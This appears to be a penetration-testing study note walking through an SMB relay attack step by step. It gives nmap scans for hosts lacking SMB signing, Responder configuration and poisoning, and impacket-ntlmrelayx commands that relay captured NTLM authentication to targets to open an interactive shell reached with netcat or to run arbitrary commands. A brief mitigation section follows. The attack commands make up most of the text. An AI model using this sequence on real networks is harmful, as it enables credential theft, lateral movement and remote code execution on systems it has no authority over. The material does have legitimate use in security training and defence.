# SMB Relay Attack Overview

Instead of using responder to capture hashes for brute force, we can also relay those hashes to specific machines and potentially gain access. 

Requirements:

- SMB signing must be disabled or not enforced. By default SMB is not enable on Workstation but it is enable on servers.
- Relayed user credentials must be admin on machine for any real value.

First step: Identify host without SMB Signing, this can be done with Nmap or Nessus. 

```bash
nmap --script=smb2-security-mode.nse -p445 "ip"
nmap --script=smb2-security-mode.nse -p445 192.168.137.137 -Pn
nmap --script=smb2-security-mode.nse -p445 192.168.137.0/24 -Pn | grep not
```

![image.png](SMB%20Relay%20Attack%20Overview/image.png)

Second step: change responder settings by turning off SMB and HTTP

```bash
sudo mousepad /etc/responder/Responder.conf
```

![image.png](SMB%20Relay%20Attack%20Overview/image%201.png)

Third Step: Run Responder again

```bash
sudo responder -I eth0 -dPv
```

![image.png](SMB%20Relay%20Attack%20Overview/image%202.png)

Fourth Step: set up the relay, so it can capture the hash and send it to the target we want. 

```bash
sudo impacket-ntlmrelayx -tf targets.txt -smb2support

sudo impacket-ntlmrelayx -tf targets.txt -smb2support -i #get an active shell too using netcat.
nc "ip" "port" 
 
sudo impacket-ntlmrelayx -tf targets.txt -smb2support -c "whoami" #use commands. 
```

Fifth step: an event should occur

![image.png](SMB%20Relay%20Attack%20Overview/image%203.png)

Sixth step: receive the hashes. 

![image.png](SMB%20Relay%20Attack%20Overview/image%204.png)

Seventh step (if trying to get a shell):

```bash
nc 127.0.0.1 11000
```

## Mitigation

Enable SMB signing on all devices but can create some performance issues with file copies. 

Disable NTLM authentication, but if Kerberos stops working , windows defaults back to NTLM. 

Account Tiering limiting domain admins to specific tasks, but is difficult to enforce. 

Local Admin Restriction can prevent lateral movement, but potentially increase the amount of service desk tickets. .

![image.png](SMB%20Relay%20Attack%20Overview/image%205.png)